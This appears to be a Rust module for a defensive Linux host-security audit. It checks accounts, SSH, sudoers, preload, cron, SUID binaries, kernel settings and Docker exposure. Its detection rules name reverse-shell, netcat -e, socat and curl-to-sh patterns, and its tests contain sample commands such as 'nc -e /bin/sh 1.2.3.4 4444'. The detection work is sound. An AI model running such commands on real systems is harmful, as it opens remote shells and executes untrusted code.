//! Native host audit: the local checks Osquery, Wazuh, Falco and CrowdSec cover at the endpoint
//! level. Reads /etc, /proc and process metadata directly; no agent, no shell commands.

use std::collections::BTreeMap;
use std::fs;
use std::path::Path;

pub struct Finding {
    pub sev: &'static str,
    pub category: &'static str,
    pub detail: String,
}

pub struct Report {
    pub lines: Vec<String>,
    pub findings: Vec<Finding>,
}

pub fn scan() -> Report {
    let mut lines = Vec::new();
    let mut findings = Vec::new();
    let mut info = BTreeMap::new();

    info.insert("host", sysinfo::System::host_name().unwrap_or_else(|| "unknown".into()));
    info.insert("os", os_pretty());
    info.insert("kernel", sysinfo::System::kernel_version().unwrap_or_else(|| "unknown".into()));
    info.insert("arch", std::env::consts::ARCH.to_string());
    info.insert("uptime", format_duration(sysinfo::System::uptime()));
    let load = sysinfo::System::load_average();
    info.insert("load", format!("{:.2} {:.2} {:.2}", load.one, load.five, load.fifteen));
    let mut sys = sysinfo::System::new_all();
    sys.refresh_all();
    info.insert("cpu", format!("{} logical cores", sys.cpus().len()));
    info.insert("memory", format!("{} MiB total", sys.total_memory() / 1024 / 1024));

    let users = passwd("/etc/passwd");
    let (roots, shell_users, weak) = user_findings(&users);
    if roots > 1 {
        findings.push(Finding { sev: "HIGH", category: "accounts", detail: format!("{roots} accounts have UID 0 (only root should)") });
    }
    if weak > 0 {
        findings.push(Finding { sev: "HIGH", category: "accounts", detail: format!("{weak} /etc/passwd entries carry a password hash instead of x") });
    }
    info.insert("users", format!("{} accounts, {} with a login shell", users.len(), shell_users));

    let ssh = sshd_config();
    if ssh.get("permitrootlogin").is_some_and(|v| v.eq_ignore_ascii_case("yes")) {
        findings.push(Finding { sev: "HIGH", category: "ssh", detail: "PermitRootLogin yes".into() });
    }
    if ssh.get("passwordauthentication").is_some_and(|v| v.eq_ignore_ascii_case("yes")) {
        findings.push(Finding { sev: "MED", category: "ssh", detail: "PasswordAuthentication yes (prefer keys)".into() });
    }
    if ssh.get("permitemptypasswords").is_some_and(|v| v.eq_ignore_ascii_case("yes")) {
        findings.push(Finding { sev: "HIGH", category: "ssh", detail: "PermitEmptyPasswords yes".into() });
    }
    let ssh_port = ssh.get("port").cloned().unwrap_or_else(|| "22".into());
    info.insert("ssh", format!("port {ssh_port}  root={}  password={}", ssh.get("permitrootlogin").map(String::as_str).unwrap_or("default"), ssh.get("passwordauthentication").map(String::as_str).unwrap_or("default")));

    let (keys, key_files, key_paths) = authorized_keys();
    for (path, reason) in &key_paths {
        findings.push(Finding { sev: "HIGH", category: "ssh", detail: format!("{path}: {reason}") });
    }
    info.insert("keys", format!("{keys} authorized keys in {key_files} files"));

    let preload = ld_preload();
    for p in &preload {
        findings.push(Finding { sev: "HIGH", category: "persistence", detail: format!("global preload: {p}") });
    }
    info.insert("preload", if preload.is_empty() { "none".into() } else { format!("{} global entries", preload.len()) });

    let sudo = sudoers();
    let mut sudo_high = 0;
    for (file, line, high) in &sudo {
        if *high {
            sudo_high += 1;
        }
        findings.push(Finding { sev: if *high { "HIGH" } else { "MED" }, category: "privesc", detail: format!("{file}: {line}") });
    }
    info.insert("sudo", format!("{} NOPASSWD rules ({sudo_high} full) ", sudo.len()));

    let units = systemd_units();
    for (unit, exec) in &units {
        findings.push(Finding { sev: "HIGH", category: "persistence", detail: format!("{unit}: writable ExecStart {exec}") });
    }
    info.insert("units", format!("{} writable-path units", units.len()));

    let listeners = listeners();
    let sensitive = [21u16, 22, 23, 25, 445, 1433, 3306, 3389, 5432, 5900, 6379, 9200, 11211];
    for (proto, addr, port) in &listeners {
        if (addr == "0.0.0.0" || addr == "::" || addr == "*") && sensitive.contains(port) {
            findings.push(Finding { sev: "MED", category: "network", detail: format!("{proto} {addr}:{port} listens on a wildcard address") });
        }
    }
    info.insert("listening", format!("{} sockets", listeners.len()));

    let mut proc_hits = 0;
    for (pid, name, cmd) in processes(&sys) {
        if let Some(reason) = suspicious_process(&cmd) {
            proc_hits += 1;
            if proc_hits <= 40 {
                findings.push(Finding { sev: "HIGH", category: "process", detail: format!("pid {pid} {name}: {reason}  [{cmd}]") });
            }
        }
    }
    info.insert("processes", format!("{} running, {proc_hits} suspicious", sys.processes().len()));

    let cron_hits = cron();
    for (file, line) in &cron_hits {
        findings.push(Finding { sev: "HIGH", category: "persistence", detail: format!("{file}: {line}") });
    }

    let suids = suid_scan();
    for path in &suids.suspicious {
        findings.push(Finding { sev: "HIGH", category: "privesc", detail: format!("SUID/SGID binary in a writable path: {path}") });
    }
    info.insert("suid", format!("{} SUID/SGID binaries ({} unusual)", suids.total, suids.suspicious.len()));

    kernel_checks(&mut findings);
    docker_checks(&mut findings, &mut lines);
    firewall_check(&mut findings);

    let shadow = shadow();
    if shadow.readable {
        if shadow.empty > 0 {
            findings.push(Finding { sev: "HIGH", category: "accounts", detail: format!("{} shadow entries have an empty password", shadow.empty) });
        }
        info.insert("shadow", format!("readable, {} entries", shadow.entries));
    } else {
        info.insert("shadow", "not readable (normal for non-root)".into());
    }

    findings.sort_by(|a, b| sev_rank(b.sev).cmp(&sev_rank(a.sev)).then(a.category.cmp(b.category)));
    lines.push(format!("Host        {}  ({})", info["host"], info["os"]));
    lines.push(format!("Kernel      {}  {}", info["kernel"], info["arch"]));
    lines.push(format!("Uptime      {}   load {}", info["uptime"], info["load"]));
    lines.push(format!("CPU / RAM   {}   {}", info["cpu"], info["memory"]));
    lines.push(format!("Users       {}", info["users"]));
    lines.push(format!("SSH         {}", info["ssh"]));
    lines.push(format!("Listeners   {}", info["listening"]));
    lines.push(format!("Processes   {}", info["processes"]));
    lines.push(format!("SUID/SGID   {}", info["suid"]));
    lines.push(format!("Shadow      {}", info["shadow"]));
    lines.push(format!("SSH keys    {}", info["keys"]));
    lines.push(format!("Preload     {}", info["preload"]));
    lines.push(format!("Sudoers     {}", info["sudo"]));
    lines.push(format!("Units       {}", info["units"]));
    lines.push(String::new());
    lines.push(format!("Findings ({})", findings.len()));
    if findings.is_empty() {
        lines.push("  (no built-in host checks fired)".into());
    }
    for f in &findings {
        lines.push(format!("  {:<5} {:<13} {}", f.sev, f.category, f.detail));
    }
    lines.push(String::new());
    lines.push("Listening sockets".into());
    for (proto, addr, port) in listeners.iter().take(80) {
        lines.push(format!("  {proto:<4} {addr}:{port}"));
    }
    if cron_hits.is_empty() {
        lines.push(String::new());
        lines.push("Cron: no download-and-execute patterns found".into());
    }
    if !suids.all.is_empty() {
        lines.push(String::new());
        lines.push(format!("SUID/SGID sample ({})", suids.all.len()));
        for p in suids.all.iter().take(60) {
            lines.push(format!("  {p}"));
        }
    }
    lines.push(String::new());
    lines.push("Local checks only: /etc, /proc and running process metadata. No agent, no shell commands, no network.".into());
    Report { lines, findings }
}

fn authorized_keys() -> (usize, usize, Vec<(String, String)>) {
    #[cfg(unix)]
    use std::os::unix::fs::PermissionsExt;
    let mut files = vec![Path::new("/root/.ssh/authorized_keys").to_path_buf()];
    if let Ok(rd) = fs::read_dir("/home") {
        for e in rd.flatten() {
            files.push(e.path().join(".ssh/authorized_keys"));
        }
    }
    let mut count = 0usize;
    let mut issues = Vec::new();
    let mut seen = 0usize;
    for p in files {
        let Ok(text) = fs::read_to_string(&p) else { continue };
        seen += 1;
        count += text.lines().filter(|l| !l.trim().is_empty() && !l.trim_start().starts_with('#')).count();
        #[cfg(unix)]
        if let Ok(m) = fs::metadata(&p) {
            if m.permissions().mode() & 0o022 != 0 {
                issues.push((p.display().to_string(), "authorized_keys is group/world writable".into()));
            }
        }
        #[cfg(unix)]
        if let Some(dir) = p.parent() {
            if let Ok(m) = fs::metadata(dir) {
                if m.permissions().mode() & 0o022 != 0 {
                    issues.push((dir.display().to_string(), ".ssh directory is group/world writable".into()));
                }
            }
        }
    }
    (count, seen, issues.into_iter().take(20).collect())
}

fn ld_preload() -> Vec<String> {
    let mut out = Vec::new();
    if let Ok(text) = fs::read_to_string("/etc/ld.so.preload") {
        for line in text.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
            out.push(format!("/etc/ld.so.preload -> {line}"));
        }
    }
    if let Ok(text) = fs::read_to_string("/etc/environment") {
        for line in text.lines().map(str::trim) {
            if let Some(rest) = line.strip_prefix("LD_PRELOAD=") {
                let v = rest.trim_matches(['"', '\'']);
                if !v.is_empty() {
                    out.push(format!("/etc/environment LD_PRELOAD={v}"));
                }
            }
        }
    }
    out.into_iter().take(20).collect()
}

fn sudoers() -> Vec<(String, String, bool)> {
    let mut files = vec![Path::new("/etc/sudoers").to_path_buf()];
    if let Ok(rd) = fs::read_dir("/etc/sudoers.d") {
        for e in rd.flatten() {
            if e.path().is_file() {
                files.push(e.path());
            }
        }
    }
    let mut out = Vec::new();
    for f in files {
        let Ok(text) = fs::read_to_string(&f) else { continue };
        sudo_lines(&f.display().to_string(), &text, &mut out);
        if out.len() >= 40 {
            break;
        }
    }
    out
}

fn sudo_lines(file: &str, text: &str, out: &mut Vec<(String, String, bool)>) {
    for line in text.lines().map(str::trim) {
        if line.is_empty() || line.starts_with('#') || line.starts_with("Defaults") {
            continue;
        }
        if line.to_ascii_uppercase().contains("NOPASSWD") {
            let upper = line.to_ascii_uppercase();
            let high = upper.contains("NOPASSWD: ALL") && (upper.starts_with("ALL") || upper.contains("ALL="));
            out.push((file.to_string(), line.chars().take(200).collect(), high));
            if out.len() >= 40 {
                return;
            }
        }
    }
}

fn systemd_units() -> Vec<(String, String)> {
    let mut out = Vec::new();
    let Ok(rd) = fs::read_dir("/etc/systemd/system") else { return out };
    for e in rd.flatten() {
        let p = e.path();
        if p.extension().map(|x| x == "service").unwrap_or(false) {
            let Ok(text) = fs::read_to_string(&p) else { continue };
            for line in text.lines().map(str::trim) {
                if let Some(rest) = line.strip_prefix("ExecStart=") {
                    let cmd = rest.trim_start_matches('-').trim();
                    if ["/tmp/", "/var/tmp/", "/dev/shm/", "/home/"].iter().any(|pre| cmd.starts_with(pre)) {
                        out.push((p.file_name().unwrap_or_default().to_string_lossy().to_string(), cmd.chars().take(200).collect()));
                        break;
                    }
                }
            }
        }
    }
    out.into_iter().take(40).collect()
}

fn sev_rank(s: &str) -> u8 {
    match s {
        "HIGH" => 3,
        "MED" => 2,
        "LOW" => 1,
        _ => 0,
    }
}

fn format_duration(secs: u64) -> String {
    let d = secs / 86_400;
    let h = (secs % 86_400) / 3_600;
    let m = (secs % 3_600) / 60;
    if d > 0 {
        format!("{d}d {h}h {m}m")
    } else {
        format!("{h}h {m}m")
    }
}

fn os_pretty() -> String {
    let Ok(text) = fs::read_to_string("/etc/os-release") else {
        return format!("{} {}", std::env::consts::OS, std::env::consts::ARCH);
    };
    text.lines()
        .find_map(|l| l.strip_prefix("PRETTY_NAME="))
        .map(|v| v.trim_matches('"').to_string())
        .unwrap_or_else(|| std::env::consts::OS.to_string())
}

struct User {
    name: String,
    uid: u32,
    shell: String,
    passwd: String,
}

fn passwd(path: &str) -> Vec<User> {
    let Ok(text) = fs::read_to_string(path) else { return Vec::new() };
    text.lines()
        .filter_map(|l| {
            let p: Vec<&str> = l.split(':').collect();
            if p.len() < 7 {
                return None;
            }
            Some(User { name: p[0].into(), passwd: p[1].into(), uid: p[2].parse().unwrap_or(u32::MAX), shell: p[6].into() })
        })
        .collect()
}

fn user_findings(users: &[User]) -> (usize, usize, usize) {
    let roots = users.iter().filter(|u| u.uid == 0).count();
    let shells = users.iter().filter(|u| !u.shell.ends_with("nologin") && !u.shell.ends_with("false") && !u.shell.is_empty()).count();
    let weak = users.iter().filter(|u| !u.passwd.is_empty() && u.passwd != "x" && u.passwd != "*" && !u.passwd.starts_with('!')).count();
    (roots, shells, weak)
}

fn sshd_config() -> BTreeMap<String, String> {
    let mut out = BTreeMap::new();
    let mut files = vec!["/etc/ssh/sshd_config".to_string()];
    if let Ok(rd) = fs::read_dir("/etc/ssh/sshd_config.d") {
        for e in rd.flatten() {
            if e.file_name().to_string_lossy().ends_with(".conf") {
                files.push(e.path().display().to_string());
            }
        }
    }
    for f in files {
        if let Ok(text) = fs::read_to_string(&f) {
            parse_sshd(&text, &mut out);
        }
    }
    out
}

fn parse_sshd(text: &str, out: &mut BTreeMap<String, String>) {
    for line in text.lines() {
        let l = line.split('#').next().unwrap_or("").trim();
        if l.is_empty() {
            continue;
        }
        let mut parts = l.split_whitespace();
        if let (Some(k), Some(v)) = (parts.next(), parts.next()) {
            out.insert(k.to_ascii_lowercase(), v.to_string());
        }
    }
}

fn listeners() -> Vec<(&'static str, String, u16)> {
    let mut out = Vec::new();
    for (file, proto) in [("/proc/net/tcp", "tcp"), ("/proc/net/tcp6", "tcp6"), ("/proc/net/udp", "udp"), ("/proc/net/udp6", "udp6")] {
        let Ok(text) = fs::read_to_string(file) else { continue };
        for line in text.lines().skip(1) {
            let f: Vec<&str> = line.split_whitespace().collect();
            if f.len() < 4 {
                continue;
            }
            let state = f[3];
            if proto.starts_with("tcp") && state != "0A" {
                continue;
            }
            let Some((addr, port)) = f[1].split_once(':') else { continue };
            let Ok(port) = u16::from_str_radix(port, 16) else { continue };
            out.push((proto, parse_proc_addr(addr), port));
        }
    }
    out.sort_by_key(|(_, _, p)| *p);
    out.dedup();
    out
}

fn parse_proc_addr(hex: &str) -> String {
    if hex.len() == 8 {
        let Ok(v) = u32::from_str_radix(hex, 16) else { return hex.into() };
        let b = v.to_le_bytes();
        format!("{}.{}.{}.{}", b[0], b[1], b[2], b[3])
    } else if hex.len() == 32 {
        // Four little-endian 32-bit words.
        let mut bytes = Vec::new();
        for i in 0..4 {
            if let Ok(v) = u32::from_str_radix(&hex[i * 8..i * 8 + 8], 16) {
                bytes.extend_from_slice(&v.to_le_bytes());
            }
        }
        if bytes.iter().all(|b| *b == 0) {
            "::".into()
        } else {
            let groups: Vec<String> = bytes.chunks(2).map(|c| format!("{:02x}{:02x}", c[0], c[1])).collect();
            groups.join(":")
        }
    } else {
        hex.into()
    }
}

fn processes(sys: &sysinfo::System) -> Vec<(u32, String, String)> {
    sys.processes()
        .iter()
        .map(|(pid, p)| {
            let cmd: Vec<String> = p.cmd().iter().map(|s| s.to_string_lossy().into_owned()).collect();
            let cmd = if cmd.is_empty() { p.name().to_string_lossy().into_owned() } else { cmd.join(" ") };
            (pid.as_u32(), p.name().to_string_lossy().into_owned(), cmd)
        })
        .collect()
}

fn suspicious_process(cmd: &str) -> Option<&'static str> {
    let l = cmd.to_ascii_lowercase();
    if ["xmrig", "minerd", "cpuminer", "kdevtmpfsi", "kinsing", "masscan", "zmap"].iter().any(|n| l.contains(n)) {
        Some("known miner / mass scanner name")
    } else if (l.contains("nc ") || l.contains("ncat ")) && l.contains(" -e ") {
        Some("netcat with a command shell")
    } else if (l.contains("bash -i") || l.contains("sh -i")) && (l.contains("/dev/tcp") || l.contains(">&") || l.contains("0<&")) {
        Some("reverse shell pattern")
    } else if (l.contains("curl") || l.contains("wget")) && (l.contains("| sh") || l.contains("| bash") || l.contains("|sh") || l.contains("|bash")) {
        Some("downloads and executes a remote script")
    } else if l.contains("base64 -d") && (l.contains("| sh") || l.contains("| bash")) {
        Some("decodes and executes a base64 payload")
    } else if l.contains("socat") && l.contains("exec:") {
        Some("socat command execution")
    } else if l.contains("chmod 777 /tmp") || l.contains("chmod -r 777 /") {
        Some("world-writable permission change")
    } else {
        None
    }
}

fn cron() -> Vec<(String, String)> {
    let mut hits = Vec::new();
    let mut files = vec![
        "/etc/crontab".to_string(),
        "/etc/anacrontab".to_string(),
    ];
    for dir in ["/etc/cron.d", "/var/spool/cron", "/var/spool/cron/crontabs"] {
        if let Ok(rd) = fs::read_dir(dir) {
            for e in rd.flatten() {
                if e.path().is_file() {
                    files.push(e.path().display().to_string());
                }
            }
        }
    }
    for f in files {
        let Ok(text) = fs::read_to_string(&f) else { continue };
        for line in text.lines() {
            let l = line.trim();
            if l.is_empty() || l.starts_with('#') {
                continue;
            }
            let low = l.to_ascii_lowercase();
            if (low.contains("curl") || low.contains("wget")) && (low.contains("| sh") || low.contains("| bash") || low.contains("|sh") || low.contains("|bash"))
                || low.contains("/dev/tcp/")
                || low.contains("base64 -d")
                || (low.contains("python") && low.contains("socket"))
            {
                hits.push((f.clone(), l.to_string()));
            }
        }
    }
    hits
}

struct Suids {
    total: usize,
    suspicious: Vec<String>,
    all: Vec<String>,
}

fn suid_scan() -> Suids {
    let mut total = 0;
    let mut all = Vec::new();
    let mut suspicious = Vec::new();
    let mut seen = 0;
    for dir in ["/usr/bin", "/usr/sbin", "/bin", "/sbin", "/usr/local/bin", "/usr/local/sbin", "/tmp", "/var/tmp"] {
        let Ok(rd) = fs::read_dir(dir) else { continue };
        for e in rd.flatten() {
            seen += 1;
            if seen > 20_000 {
                break;
            }
            let p = e.path();
            let Ok(md) = e.metadata() else { continue };
            if !md.is_file() {
                continue;
            }
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                let mode = md.permissions().mode();
                if mode & 0o6000 != 0 {
                    total += 1;
                    let s = p.display().to_string();
                    if dir == "/tmp" || dir == "/var/tmp" || dir.starts_with("/home") {
                        suspicious.push(s.clone());
                    }
                    if all.len() < 200 {
                        all.push(s);
                    }
                }
            }
        }
    }
    Suids { total, suspicious, all }
}

fn read_sys(path: &str) -> Option<String> {
    fs::read_to_string(path).ok().map(|s| s.trim().to_string())
}

fn kernel_checks(findings: &mut Vec<Finding>) {
    if read_sys("/proc/sys/kernel/randomize_va_space").as_deref() == Some("0") {
        findings.push(Finding { sev: "HIGH", category: "kernel", detail: "ASLR is disabled (randomize_va_space=0)".into() });
    }
    if read_sys("/proc/sys/kernel/dmesg_restrict").as_deref() == Some("0") {
        findings.push(Finding { sev: "LOW", category: "kernel", detail: "dmesg is readable by unprivileged users".into() });
    }
    if read_sys("/proc/sys/kernel/kptr_restrict").as_deref() == Some("0") {
        findings.push(Finding { sev: "LOW", category: "kernel", detail: "kernel pointers are exposed to unprivileged users".into() });
    }
    if read_sys("/proc/sys/net/ipv4/conf/all/accept_redirects").as_deref() == Some("1") {
        findings.push(Finding { sev: "MED", category: "network", detail: "ICMP redirects are accepted".into() });
    }
    if read_sys("/proc/sys/net/ipv4/conf/all/rp_filter").as_deref() == Some("0") {
        findings.push(Finding { sev: "MED", category: "network", detail: "reverse-path filtering is disabled".into() });
    }
    if read_sys("/proc/sys/kernel/unprivileged_bpf_disabled").as_deref() == Some("0") {
        findings.push(Finding { sev: "LOW", category: "kernel", detail: "unprivileged BPF is enabled".into() });
    }
}

fn docker_checks(findings: &mut Vec<Finding>, lines: &mut Vec<String>) {
    let sock = Path::new("/var/run/docker.sock");
    if let Ok(md) = fs::metadata(sock) {
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = md.permissions().mode();
            lines.push(format!("Docker      socket mode {:o}", mode & 0o777));
            if mode & 0o002 != 0 {
                findings.push(Finding { sev: "HIGH", category: "container", detail: "docker.sock is world-writable".into() });
            }
        }
    }
    if let Ok(text) = fs::read_to_string("/etc/docker/daemon.json") {
        if text.contains("0.0.0.0:2375") || text.contains("\"hosts\": [\"tcp://") {
            findings.push(Finding { sev: "HIGH", category: "container", detail: "Docker daemon exposes a TCP socket".into() });
        }
    }
}

fn firewall_check(findings: &mut Vec<Finding>) {
    let ufw = fs::read_to_string("/etc/ufw/ufw.conf").ok().is_some_and(|t| t.lines().any(|l| l.trim() == "ENABLED=yes"));
    let firewalld = Path::new("/run/firewalld").exists() || Path::new("/etc/firewalld").exists();
    let nft = fs::read_to_string("/etc/nftables.conf").ok().is_some_and(|t| t.lines().any(|l| !l.trim().is_empty() && !l.trim().starts_with('#')));
    if !ufw && !firewalld && !nft {
        findings.push(Finding { sev: "LOW", category: "firewall", detail: "no enabled host firewall configuration detected".into() });
    }
}

struct Shadow {
    readable: bool,
    entries: usize,
    empty: usize,
}

fn shadow() -> Shadow {
    let Ok(text) = fs::read_to_string("/etc/shadow") else { return Shadow { readable: false, entries: 0, empty: 0 } };
    let mut entries = 0;
    let mut empty = 0;
    for line in text.lines() {
        let f: Vec<&str> = line.split(':').collect();
        if f.len() < 2 {
            continue;
        }
        entries += 1;
        if f[1].is_empty() {
            empty += 1;
        }
    }
    Shadow { readable: true, entries, empty }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn passwd_uids_and_hashes() {
        let users = vec![
            User { name: "root".into(), uid: 0, shell: "/bin/bash".into(), passwd: "x".into() },
            User { name: "toor".into(), uid: 0, shell: "/bin/bash".into(), passwd: "x".into() },
            User { name: "bad".into(), uid: 1000, shell: "/bin/bash".into(), passwd: "$6$hash".into() },
            User { name: "svc".into(), uid: 999, shell: "/usr/sbin/nologin".into(), passwd: "!".into() },
        ];
        let (roots, shells, weak) = user_findings(&users);
        assert_eq!((roots, shells, weak), (2, 3, 1));
    }

    #[test]
    fn sshd_last_value_wins() {
        let mut m = BTreeMap::new();
        parse_sshd("PermitRootLogin yes\nPasswordAuthentication no\n", &mut m);
        parse_sshd("PermitRootLogin no\n", &mut m);
        assert_eq!(m.get("permitrootlogin").map(String::as_str), Some("no"));
        assert_eq!(m.get("passwordauthentication").map(String::as_str), Some("no"));
    }

    #[test]
    fn proc_addresses() {
        assert_eq!(parse_proc_addr("0100007F"), "127.0.0.1");
        assert_eq!(parse_proc_addr("00000000"), "0.0.0.0");
        assert_eq!(parse_proc_addr("00000000000000000000000000000000"), "::");
    }

    #[test]
    fn sudoers_and_preload_parsers() {
        let mut out = Vec::new();
        sudo_lines("/etc/sudoers.test", "root ALL=(ALL:ALL) NOPASSWD: ALL\n%sudo ALL=(ALL) NOPASSWD: /bin/systemctl\n# comment\n", &mut out);
        assert_eq!(out.len(), 2);
        assert!(out[0].2);
        assert!(!out[1].2);
        assert!(sudoers().len() < 1000);
        let _ = ld_preload();
        let _ = systemd_units();
    }

    #[test]
    fn shell_patterns() {
        assert!(suspicious_process("/bin/bash -c curl http://x | sh").is_some());
        assert!(suspicious_process("nc -e /bin/sh 1.2.3.4 4444").is_some());
        assert!(suspicious_process("/usr/bin/vim").is_none());
    }
}
